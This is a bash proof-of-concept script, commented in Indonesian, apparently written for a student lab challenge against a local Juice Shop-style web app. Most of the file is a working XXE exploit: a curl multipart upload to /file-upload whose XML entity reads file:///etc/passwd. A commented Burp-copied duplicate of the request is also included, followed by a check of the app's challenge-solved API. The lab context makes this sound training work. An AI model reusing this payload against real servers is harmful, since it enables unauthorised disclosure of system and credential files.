# ds-<NIM> — PoC otomatis untuk <challenge>
set -e
BASE="http://localhost:3000"

# ...kirim request eksploit (payload ber-watermark ds-<NIM>)...

#auto copy dari burp suit request, salah karena content length bermasalah, jadi hapus content length
# curl --path-as-is -i -s -k -X $'POST' \
#     -H $'Host: localhost:3000' -H $'Content-Length: 474' -H $'sec-ch-ua-platform: \"Windows\"' -H $'Authorization: Bearer null' -H $'Accept-Language: en-US,en;q=0.9' -H $'sec-ch-ua: \"Not A(Brand\";v=\"99\", \"Chromium\";v=\"154\"' -H $'Content-Type: multipart/form-data; boundary=----WebKitFormBoundarylLpAOYwQZkynZrPK' -H $'sec-ch-ua-mobile: ?0' -H $'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36' -H $'Accept: */*' -H $'Origin: http://localhost:3000' -H $'Sec-Fetch-Site: same-origin' -H $'Sec-Fetch-Mode: cors' -H $'Sec-Fetch-Dest: empty' -H $'Referer: http://localhost:3000/' -H $'Accept-Encoding: gzip, deflate, br' -H $'Connection: keep-alive' \
#     -b $'language=en; welcomebanner_status=dismiss' \
#     --data-binary $'------WebKitFormBoundarylLpAOYwQZkynZrPK\x0d\x0aContent-Disposition: form-data; name=\"file\"; filename=\"payload.xml.zip\"\x0d\x0aContent-Type: application/x-zip-compressed\x0d\x0a\x0d\x0a<?xml version=\"1.0\" encoding=\"UTF-8\"?>\x0d\x0a<!DOCTYPE foo [\x0d\x0a  <!ELEMENT foo ANY >\x0d\x0a  <!ENTITY xxe SYSTEM \"file:///etc/passwd\">\x0d\x0a]>\x0d\x0a<trades>\x0d\x0a  <metadata>\x0d\x0a    <trader>\x0d\x0a      <foo>&xxe;</foo>\x0d\x0a      <!-- ds-245150200111024 -->\x0d\x0a    </trader>\x0d\x0a  </metadata>\x0d\x0a</trades>\x0d\x0a\x0d\x0a------WebKitFormBoundarylLpAOYwQZkynZrPK--\x0d\x0a' \
#     $'http://localhost:3000/file-upload'


curl --path-as-is -i -s -k -X POST \
    -H "Host: ${BASE}" \
    -H 'Content-Type: multipart/form-data; boundary=----WebKitFormBoundarylLpAOYwQZkynZrPK' \
    -b 'language=en; welcomebanner_status=dismiss' \
    --data-binary $'------WebKitFormBoundarylLpAOYwQZkynZrPK\r\nContent-Disposition: form-data; name="file"; filename="payload.xml"\r\nContent-Type: application/xml\r\n\r\n<?xml version="1.0" encoding="UTF-8"?>\r\n<!DOCTYPE foo [\r\n  <!ELEMENT foo ANY >\r\n  <!ENTITY xxe SYSTEM "file:///etc/passwd">\r\n]>\r\n<trades>\r\n  <metadata>\r\n    <trader>\r\n      <foo>&xxe;</foo>\r\n      <!-- ds-245150200111024 -->\r\n    </trader>\r\n  </metadata>\r\n</trades>\r\n\r\n------WebKitFormBoundarylLpAOYwQZkynZrPK--\r\n' \
    "${BASE}/file-upload"

    #hapus content length yang bermasalah dari burp suit copy

echo "=============================STATUS============================="
solved=$(curl -s "$BASE/api/Challenges/?key=xxeFileDisclosureChallenge" | grep -o '"solved":[a-z]*')
echo "$solved"
# exit 0 bila masih rentan (solved:true), exit 1 bila sudah aman
[ "$solved" = '"solved":true' ]